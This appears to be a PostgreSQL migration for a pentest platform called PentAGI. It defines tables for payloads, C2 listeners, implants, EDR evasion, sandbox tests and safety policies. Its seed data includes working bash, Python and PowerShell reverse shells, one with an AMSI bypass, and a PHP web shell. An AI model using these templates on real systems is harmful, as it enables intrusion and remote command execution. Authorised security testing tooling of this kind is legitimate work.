-- Migration: Add Payload Generation and Exploit Capability Tables
-- Created for PentAGI Enterprise Payload & Exploit System

-- ============================================
-- ENUM TYPES
-- ============================================

CREATE TYPE payload_type AS ENUM (
    'reverse_shell', 
    'bind_shell', 
    'c2_implant', 
    'memory_injection', 
    'privilege_escalation',
    'web_shell',
    'cmd_execution',
    'worm'  -- Disabled by default for safety
);

CREATE TYPE obfuscation_level AS ENUM (
    'none', 
    'basic', 
    'medium', 
    'advanced'
);

CREATE TYPE payload_status AS ENUM (
    'pending',
    'generating',
    'generated',
    'obfuscating',
    'compiling',
    'ready',
    'testing',
    'tested',
    'failed',
    'blocked'
);

CREATE TYPE risk_level AS ENUM (
    'low',
    'medium',
    'high',
    'critical'
);

-- ============================================
-- MAIN PAYLOADS TABLE
-- ============================================

CREATE TABLE payloads (
    id UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    
    -- Relationships
    action_id UUID REFERENCES actions(id) ON DELETE SET NULL,
    flow_id INTEGER REFERENCES flows(id) ON DELETE CASCADE,
    subtask_id UUID REFERENCES subtasks(id) ON DELETE SET NULL,
    created_by UUID REFERENCES users(id) ON DELETE SET NULL,
    
    -- Vulnerability Context
    vulnerability_id VARCHAR(100), -- CVE-ID or custom identifier
    cve_score FLOAT, -- CVSS score (0.0 - 10.0)
    vulnerability_description TEXT,
    
    -- Payload Classification
    payload_type payload_type NOT NULL,
    status payload_status DEFAULT 'pending',
    risk_level risk_level DEFAULT 'medium',
    
    -- Technical Specifications
    language VARCHAR(50), -- python, bash, powershell, csharp, go, c, java, php, ruby
    code TEXT NOT NULL,
    obfuscated_code TEXT,
    compiled_path VARCHAR(500), -- path to binary if compiled
    obfuscation_level obfuscation_level DEFAULT 'none',
    
    -- Target Information
    target_os VARCHAR(50), -- linux, windows, darwin
    target_arch VARCHAR(20), -- amd64, arm64, 386, arm
    target_ip INET,
    target_hostname VARCHAR(255),
    
    -- Evasion & EDR
    evasion_tags TEXT[], -- ['amsi_bypass', 'etw_bypass', 'sleep_obfuscation']
    edr_type VARCHAR(100), -- crowdstrike, defender, carbon_black, etc.
    
    -- Listener Configuration
    listener_host VARCHAR(100),
    listener_port INTEGER,
    protocol VARCHAR(20), -- tcp, https, dns, smb, icmp
    
    -- C2 Framework Integration
    c2_framework VARCHAR(50), -- metasploit, sliver, cobalt_strike, custom, https
    c2_listener_id VARCHAR(100), -- Reference to C2 listener
    implant_id VARCHAR(100), -- Reference to generated implant
    
    -- Testing & Validation
    success_rate FLOAT DEFAULT 0.0,
    tested BOOLEAN DEFAULT false,
    test_results JSONB DEFAULT '{}', -- sandbox test output
    detection_rate FLOAT DEFAULT 0.0, -- EDR detection percentage
    
    -- Metadata & Configuration
    metadata JSONB DEFAULT '{}', -- additional config (sleep_time, jitter, user_agent, etc.)
    
    -- Timestamps
    created_at TIMESTAMP WITH TIME ZONE DEFAULT CURRENT_TIMESTAMP,
    updated_at TIMESTAMP WITH TIME ZONE DEFAULT CURRENT_TIMESTAMP,
    generated_at TIMESTAMP WITH TIME ZONE,
    tested_at TIMESTAMP WITH TIME ZONE,
    
    -- Constraints
    CONSTRAINT valid_cve_score CHECK (cve_score >= 0 AND cve_score <= 10),
    CONSTRAINT valid_success_rate CHECK (success_rate >= 0 AND success_rate <= 100),
    CONSTRAINT valid_listener_port CHECK (listener_port >= 1 AND listener_port <= 65535),
    CONSTRAINT valid_language CHECK (language IN (
        'python', 'bash', 'powershell', 'csharp', 'go', 'c', 'cpp', 
        'java', 'php', 'jsp', 'aspx', 'ruby', 'perl', 'javascript'
    ))
);

-- Indexes for performance
CREATE INDEX idx_payloads_vuln ON payloads(vulnerability_id);
CREATE INDEX idx_payloads_flow ON payloads(flow_id);
CREATE INDEX idx_payloads_type ON payloads(payload_type);
CREATE INDEX idx_payloads_status ON payloads(status);
CREATE INDEX idx_payloads_created ON payloads(created_at);
CREATE INDEX idx_payloads_user ON payloads(created_by);
CREATE INDEX idx_payloads_evasion ON payloads USING GIN(evasion_tags);
CREATE INDEX idx_payloads_metadata ON payloads USING GIN(metadata);

-- ============================================
-- PAYLOAD TEMPLATES TABLE
-- ============================================

CREATE TABLE payload_templates (
    id UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    
    name VARCHAR(100) NOT NULL UNIQUE,
    description TEXT,
    payload_type payload_type NOT NULL,
    language VARCHAR(50) NOT NULL,
    
    -- Template content
    template_code TEXT NOT NULL,
    variables JSONB DEFAULT '[]', -- Array of variable names
    
    -- Target compatibility
    supported_os TEXT[], -- ['linux', 'windows', 'darwin']
    supported_arch TEXT[], -- ['amd64', 'arm64', '386', 'arm']
    
    -- Evasion capabilities
    supports_evasion BOOLEAN DEFAULT false,
    evasion_techniques TEXT[],
    
    -- Metadata
    author VARCHAR(100),
    version VARCHAR(20) DEFAULT '1.0.0',
    tags TEXT[],
    is_builtin BOOLEAN DEFAULT false,
    is_active BOOLEAN DEFAULT true,
    
    created_at TIMESTAMP WITH TIME ZONE DEFAULT CURRENT_TIMESTAMP,
    updated_at TIMESTAMP WITH TIME ZONE DEFAULT CURRENT_TIMESTAMP,
    
    created_by UUID REFERENCES users(id) ON DELETE SET NULL
);

CREATE INDEX idx_payload_templates_type ON payload_templates(payload_type);
CREATE INDEX idx_payload_templates_lang ON payload_templates(language);
CREATE INDEX idx_payload_templates_active ON payload_templates(is_active);

-- ============================================
-- C2 LISTENERS TABLE
-- ============================================

CREATE TABLE c2_listeners (
    id UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    
    name VARCHAR(100) NOT NULL,
    framework VARCHAR(50) NOT NULL, -- metasploit, sliver, cobalt_strike, custom
    
    -- Listener configuration
    listener_type VARCHAR(50), -- http, https, tcp, dns, smb
    host VARCHAR(100) NOT NULL,
    port INTEGER NOT NULL,
    
    -- External reference (framework-specific ID)
    external_id VARCHAR(100),
    
    -- Status
    status VARCHAR(20) DEFAULT 'stopped', -- stopped, starting, running, error
    
    -- Payloads using this listener
    payload_count INTEGER DEFAULT 0,
    
    -- Configuration
    config JSONB DEFAULT '{}', -- framework-specific settings
    
    -- SSL/TLS
    ssl_cert_path VARCHAR(500),
    ssl_key_path VARCHAR(500),
    
    -- Authentication
    auth_token VARCHAR(255),
    
    created_at TIMESTAMP WITH TIME ZONE DEFAULT CURRENT_TIMESTAMP,
    updated_at TIMESTAMP WITH TIME ZONE DEFAULT CURRENT_TIMESTAMP,
    started_at TIMESTAMP WITH TIME ZONE,
    created_by UUID REFERENCES users(id) ON DELETE SET NULL,
    
    CONSTRAINT valid_c2_port CHECK (port >= 1 AND port <= 65535)
);

CREATE INDEX idx_c2_listeners_framework ON c2_listeners(framework);
CREATE INDEX idx_c2_listeners_status ON c2_listeners(status);
CREATE INDEX idx_c2_listeners_external ON c2_listeners(external_id);

-- ============================================
-- C2 IMPLANTS/Sessions TABLE
-- ============================================

CREATE TABLE c2_implants (
    id UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    
    payload_id UUID REFERENCES payloads(id) ON DELETE SET NULL,
    listener_id UUID REFERENCES c2_listeners(id) ON DELETE SET NULL,
    
    -- Implant identification
    implant_uuid VARCHAR(100) UNIQUE, -- Unique identifier for the implant
    session_id VARCHAR(100), -- Framework-specific session ID
    
    -- Target information
    target_ip INET,
    target_hostname VARCHAR(255),
    target_os VARCHAR(50),
    target_arch VARCHAR(20),
    target_user VARCHAR(100),
    target_privilege VARCHAR(20), -- user, admin, system, root
    
    -- Connection status
    status VARCHAR(20) DEFAULT 'disconnected', -- disconnected, connecting, connected, dead
    last_seen TIMESTAMP WITH TIME ZONE,
    
    -- Communication
    checkin_interval INTEGER DEFAULT 60, -- seconds
    jitter_percent INTEGER DEFAULT 10,
    
    -- Metadata
    metadata JSONB DEFAULT '{}',
    
    created_at TIMESTAMP WITH TIME ZONE DEFAULT CURRENT_TIMESTAMP,
    connected_at TIMESTAMP WITH TIME ZONE,
    disconnected_at TIMESTAMP WITH TIME ZONE,
    
    CONSTRAINT valid_jitter CHECK (jitter_percent >= 0 AND jitter_percent <= 100)
);

CREATE INDEX idx_c2_implants_payload ON c2_implants(payload_id);
CREATE INDEX idx_c2_implants_listener ON c2_implants(listener_id);
CREATE INDEX idx_c2_implants_status ON c2_implants(status);
CREATE INDEX idx_c2_implants_session ON c2_implants(session_id);

-- ============================================
-- AUDIT LOG TABLE (Compliance & Governance)
-- ============================================

CREATE TABLE payload_audit_log (
    id UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    
    -- User information
    user_id UUID REFERENCES users(id) ON DELETE SET NULL,
    username VARCHAR(100),
    
    -- Action details
    action VARCHAR(50) NOT NULL CHECK (action IN (
        'generate', 'regenerate', 'test', 'download', 'execute', 
        'delete', 'obfuscate', 'compile', 'deploy', 'approve',
        'reject', 'view', 'modify', 'create_listener', 'delete_listener'
    )),
    
    -- Target payload/object
    payload_id UUID REFERENCES payloads(id) ON DELETE SET NULL,
    listener_id UUID REFERENCES c2_listeners(id) ON DELETE SET NULL,
    object_type VARCHAR(50), -- payload, listener, implant, template
    
    -- Request context
    ip_address INET,
    user_agent TEXT,
    
    -- Business justification (required for high-risk actions)
    justification TEXT NOT NULL,
    
    -- Risk assessment
    risk_level risk_level,
    
    -- Approval workflow
    requires_approval BOOLEAN DEFAULT false,
    approved_by UUID REFERENCES users(id) ON DELETE SET NULL,
    approved_at TIMESTAMP WITH TIME ZONE,
    approval_notes TEXT,
    
    -- Action result
    success BOOLEAN,
    error_message TEXT,
    
    -- Additional details
    details JSONB DEFAULT '{}',
    
    -- Immutable timestamp
    timestamp TIMESTAMP WITH TIME ZONE DEFAULT CURRENT_TIMESTAMP
);

-- Indexes for audit queries
CREATE INDEX idx_audit_user ON payload_audit_log(user_id);
CREATE INDEX idx_audit_action ON payload_audit_log(action);
CREATE INDEX idx_audit_payload ON payload_audit_log(payload_id);
CREATE INDEX idx_audit_timestamp ON payload_audit_log(timestamp);
CREATE INDEX idx_audit_risk ON payload_audit_log(risk_level);
CREATE INDEX idx_audit_details ON payload_audit_log USING GIN(details);

-- Partitioning for audit log (optional, for large deployments)
-- CREATE TABLE payload_audit_log_partitioned (LIKE payload_audit_log) PARTITION BY RANGE (timestamp);

-- ============================================
-- SANDBOX TEST RESULTS TABLE
-- ============================================

CREATE TABLE sandbox_tests (
    id UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    
    payload_id UUID REFERENCES payloads(id) ON DELETE CASCADE,
    
    -- Test configuration
    sandbox_profile VARCHAR(100) NOT NULL, -- windows-2019-crowdstrike, ubuntu-20.04, etc.
    edr_type VARCHAR(100),
    
    -- Test results
    status VARCHAR(20) DEFAULT 'pending', -- pending, running, completed, failed, timeout
    
    -- Execution results
    executed BOOLEAN DEFAULT false,
    execution_success BOOLEAN,
    execution_time_ms INTEGER,
    
    -- Detection results
    detected_by_edr BOOLEAN DEFAULT false,
    detection_details JSONB DEFAULT '{}',
    
    -- Network activity
    network_connections JSONB DEFAULT '[]',
    dns_queries JSONB DEFAULT '[]',
    
    -- File system activity
    file_creations JSONB DEFAULT '[]',
    file_modifications JSONB DEFAULT '[]',
    
    -- Process activity
    process_spawns JSONB DEFAULT '[]',
    
    -- Callback verification
    callback_received BOOLEAN DEFAULT false,
    callback_time TIMESTAMP WITH TIME ZONE,
    
    -- Artifacts
    screenshot_path VARCHAR(500),
    pcap_path VARCHAR(500),
    log_path VARCHAR(500),
    
    -- Full logs
    stdout TEXT,
    stderr TEXT,
    
    -- Summary
    summary TEXT,
    recommendations TEXT[],
    
    created_at TIMESTAMP WITH TIME ZONE DEFAULT CURRENT_TIMESTAMP,
    started_at TIMESTAMP WITH TIME ZONE,
    completed_at TIMESTAMP WITH TIME ZONE,
    
    CONSTRAINT valid_execution_time CHECK (execution_time_ms >= 0)
);

CREATE INDEX idx_sandbox_tests_payload ON sandbox_tests(payload_id);
CREATE INDEX idx_sandbox_tests_status ON sandbox_tests(status);
CREATE INDEX idx_sandbox_tests_profile ON sandbox_tests(sandbox_profile);

-- ============================================
-- SAFETY POLICY TABLE
-- ============================================

CREATE TABLE safety_policies (
    id UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    
    name VARCHAR(100) NOT NULL UNIQUE,
    description TEXT,
    
    -- Policy type
    policy_type VARCHAR(50) NOT NULL, -- ip_whitelist, ip_blacklist, payload_type_block, time_restriction
    
    -- Policy configuration
    config JSONB NOT NULL DEFAULT '{}',
    
    -- Enforcement
    is_active BOOLEAN DEFAULT true,
    enforcement_mode VARCHAR(20) DEFAULT 'block', -- block, warn, log
    
    -- Scope
    applies_to_users UUID[], -- NULL means all users
    applies_to_groups UUID[], -- NULL means all groups
    
    created_at TIMESTAMP WITH TIME ZONE DEFAULT CURRENT_TIMESTAMP,
    updated_at TIMESTAMP WITH TIME ZONE DEFAULT CURRENT_TIMESTAMP,
    created_by UUID REFERENCES users(id) ON DELETE SET NULL
);

CREATE INDEX idx_safety_policies_type ON safety_policies(policy_type);
CREATE INDEX idx_safety_policies_active ON safety_policies(is_active);

-- ============================================
-- UPDATE EXISTING TABLES
-- ============================================

-- Add payload-related action types to existing enum (if actions table exists)
-- Note: This assumes the actions table already exists in PentAGI

-- Add new artifact types
DO $$
BEGIN
    -- Check if artifact_type enum exists and add new values
    IF EXISTS (SELECT 1 FROM pg_type WHERE typname = 'artifact_type') THEN
        ALTER TYPE artifact_type ADD VALUE IF NOT EXISTS 'payload';
        ALTER TYPE artifact_type ADD VALUE IF NOT EXISTS 'exploit_binary';
        ALTER TYPE artifact_type ADD VALUE IF NOT EXISTS 'c2_implant';
        ALTER TYPE artifact_type ADD VALUE IF NOT EXISTS 'sandbox_report';
    END IF;
EXCEPTION
    WHEN duplicate_object THEN NULL;
END $$;

-- Add new action types
DO $$
BEGIN
    IF EXISTS (SELECT 1 FROM pg_type WHERE typname = 'action_type') THEN
        ALTER TYPE action_type ADD VALUE IF NOT EXISTS 'payload_generate';
        ALTER TYPE action_type ADD VALUE IF NOT EXISTS 'payload_obfuscate';
        ALTER TYPE action_type ADD VALUE IF NOT EXISTS 'payload_compile';
        ALTER TYPE action_type ADD VALUE IF NOT EXISTS 'payload_test';
        ALTER TYPE action_type ADD VALUE IF NOT EXISTS 'exploit_deploy';
        ALTER TYPE action_type ADD VALUE IF NOT EXISTS 'c2_listener_create';
    END IF;
EXCEPTION
    WHEN duplicate_object THEN NULL;
END $$;

-- Add new subtask types
DO $$
BEGIN
    IF EXISTS (SELECT 1 FROM pg_type WHERE typname = 'subtask_type') THEN
        ALTER TYPE subtask_type ADD VALUE IF NOT EXISTS 'payload_generation';
        ALTER TYPE subtask_type ADD VALUE IF NOT EXISTS 'payload_testing';
        ALTER TYPE subtask_type ADD VALUE IF NOT EXISTS 'c2_setup';
    END IF;
EXCEPTION
    WHEN duplicate_object THEN NULL;
END $$;

-- ============================================
-- TRIGGERS FOR UPDATED_AT
-- ============================================

CREATE OR REPLACE FUNCTION update_updated_at_column()
RETURNS TRIGGER AS $$
BEGIN
    NEW.updated_at = CURRENT_TIMESTAMP;
    RETURN NEW;
END;
$$ language 'plpgsql';

CREATE TRIGGER update_payloads_updated_at BEFORE UPDATE ON payloads
    FOR EACH ROW EXECUTE FUNCTION update_updated_at_column();

CREATE TRIGGER update_payload_templates_updated_at BEFORE UPDATE ON payload_templates
    FOR EACH ROW EXECUTE FUNCTION update_updated_at_column();

CREATE TRIGGER update_c2_listeners_updated_at BEFORE UPDATE ON c2_listeners
    FOR EACH ROW EXECUTE FUNCTION update_updated_at_column();

CREATE TRIGGER update_c2_implants_updated_at BEFORE UPDATE ON c2_implants
    FOR EACH ROW EXECUTE FUNCTION update_updated_at_column();

CREATE TRIGGER update_safety_policies_updated_at BEFORE UPDATE ON safety_policies
    FOR EACH ROW EXECUTE FUNCTION update_updated_at_column();

-- ============================================
-- SEED DATA: Default Templates
-- ============================================

INSERT INTO payload_templates (name, description, payload_type, language, template_code, variables, supported_os, supports_evasion, tags, is_builtin) VALUES
(
    'bash_reverse_shell',
    'Classic Bash reverse shell using /dev/tcp',
    'reverse_shell',
    'bash',
    '#!/bin/bash
# Bash Reverse Shell - {{.Name}}
# Target: {{.TargetOS}}/{{.TargetArch}}

LHOST="{{.ListenerHost}}"
LPORT={{.ListenerPort}}

/bin/bash -i >& /dev/tcp/$LHOST/$LPORT 0>&1 &',
    '["LHOST", "LPORT", "Name", "TargetOS", "TargetArch"]',
    ARRAY['linux'],
    false,
    ARRAY['basic', 'linux', 'bash'],
    true
),
(
    'python_reverse_shell',
    'Python reverse shell with error handling',
    'reverse_shell',
    'python',
    '#!/usr/bin/env python3
"""
Python Reverse Shell - {{.Name}}
Target: {{.TargetOS}}/{{.TargetArch}}
"""

import socket
import subprocess
import os

LHOST = "{{.ListenerHost}}"
LPORT = {{.ListenerPort}}

def main():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((LHOST, LPORT))
        
        os.dup2(s.fileno(), 0)
        os.dup2(s.fileno(), 1)
        os.dup2(s.fileno(), 2)
        
        subprocess.call(["/bin/sh", "-i"])
    except Exception as e:
        pass  # Silent failure

if __name__ == "__main__":
    main()',
    '["LHOST", "LPORT", "Name", "TargetOS", "TargetArch"]',
    ARRAY['linux', 'darwin', 'windows'],
    true,
    ARRAY['basic', 'python', 'cross-platform'],
    true
),
(
    'powershell_reverse_shell',
    'PowerShell reverse shell with AMSI bypass option',
    'reverse_shell',
    'powershell',
    '# PowerShell Reverse Shell - {{.Name}}
# Target: {{.TargetOS}}/{{.TargetArch}}
# EDR: {{.EDRType}}

$LHOST = "{{.ListenerHost}}"
$LPORT = {{.ListenerPort}}

{{if .AMSIBypass}}
# AMSI Bypass
$a = [Ref].Assembly.GetTypes() | ForEach-Object { if ($_.Name -like "*iUtils") { $_ } }
$b = $a.GetFields("NonPublic,Static") | ForEach-Object { if ($_.Name -like "*Context") { $_ } }
$b.SetValue($null, [IntPtr]::Zero)
{{end}}

$client = New-Object System.Net.Sockets.TCPClient($LHOST, $LPORT)
$stream = $client.GetStream()
$writer = New-Object System.IO.StreamWriter($stream)
$reader = New-Object System.IO.StreamReader($stream)

while ($client.Connected) {
    $writer.Write("PS> ")
    $writer.Flush()
    $cmd = $reader.ReadLine()
    if ($cmd -eq "exit") { break }
    try {
        $output = Invoke-Expression $cmd 2>&1 | Out-String
        $writer.WriteLine($output)
    } catch {
        $writer.WriteLine($_.Exception.Message)
    }
    $writer.Flush()
}

$client.Close()',
    '["LHOST", "LPORT", "Name", "TargetOS", "TargetArch", "EDRType", "AMSIBypass"]',
    ARRAY['windows'],
    true,
    ARRAY['windows', 'powershell', 'amsi'],
    true
),
(
    'php_web_shell',
    'Minimal PHP web shell for command execution',
    'web_shell',
    'php',
    '<?php
/**
 * PHP Web Shell - {{.Name}}
 * Target: {{.TargetOS}}/{{.TargetArch}}
 */

if (isset($_REQUEST["cmd"])) {
    $cmd = $_REQUEST["cmd"];
    echo "<pre>";
    system($cmd);
    echo "</pre>";
} else {
    echo "OK";
}
?>',
    '["Name", "TargetOS", "TargetArch"]',
    ARRAY['linux', 'windows'],
    false,
    ARRAY['web', 'php', 'minimal'],
    true
)
ON CONFLICT (name) DO NOTHING;

-- ============================================
-- SEED DATA: Default Safety Policies
-- ============================================

INSERT INTO safety_policies (name, description, policy_type, config, enforcement_mode, is_active) VALUES
(
    'block_external_ips',
    'Block payload generation for external/public IP addresses',
    'ip_whitelist',
    '{
        "allowed_ranges": ["10.0.0.0/8", "172.16.0.0/12", "192.168.0.0/16", "127.0.0.0/8"],
        "description": "Only allow RFC1918 private IP ranges"
    }',
    'block',
    true
),
(
    'block_worm_payloads',
    'Block worm-type payloads (self-propagating)',
    'payload_type_block',
    '{
        "blocked_types": ["worm"],
        "description": "Worm payloads are disabled by security policy"
    }',
    'block',
    true
),
(
    'require_approval_critical',
    'Require approval for critical vulnerability exploits (CVSS > 9.0)',
    'risk_approval',
    '{
        "cvss_threshold": 9.0,
        "description": "Critical exploits require manager approval"
    }',
    'block',
    true
)
ON CONFLICT (name) DO NOTHING;

-- ============================================
-- VIEWS FOR REPORTING
-- ============================================

CREATE VIEW payload_statistics AS
SELECT 
    p.payload_type,
    p.language,
    p.target_os,
    p.obfuscation_level,
    COUNT(*) as total_count,
    AVG(p.success_rate) as avg_success_rate,
    SUM(CASE WHEN p.tested THEN 1 ELSE 0 END) as tested_count,
    SUM(CASE WHEN p.tested AND (p.test_results->>''success'')::boolean THEN 1 ELSE 0 END) as successful_count
FROM payloads p
GROUP BY p.payload_type, p.language, p.target_os, p.obfuscation_level;

CREATE VIEW audit_summary_daily AS
SELECT 
    DATE(timestamp) as date,
    action,
    risk_level,
    COUNT(*) as count,
    SUM(CASE WHEN success THEN 1 ELSE 0 END) as success_count
FROM payload_audit_log
GROUP BY DATE(timestamp), action, risk_level;

-- ============================================
-- COMMENTS FOR DOCUMENTATION
-- ============================================

COMMENT ON TABLE payloads IS 'Stores generated exploit payloads with full context and metadata';
COMMENT ON TABLE payload_audit_log IS 'Immutable audit trail for compliance and security monitoring';
COMMENT ON TABLE c2_listeners IS 'C2 framework listener configurations and status';
COMMENT ON TABLE c2_implants IS 'Active C2 implant sessions and their status';
COMMENT ON TABLE sandbox_tests IS 'Sandbox testing results for payload validation';
COMMENT ON TABLE safety_policies IS 'Configurable safety policies for payload generation governance';

-- Migration complete
SELECT 'Migration 001_add_payload_tables completed successfully' as status;
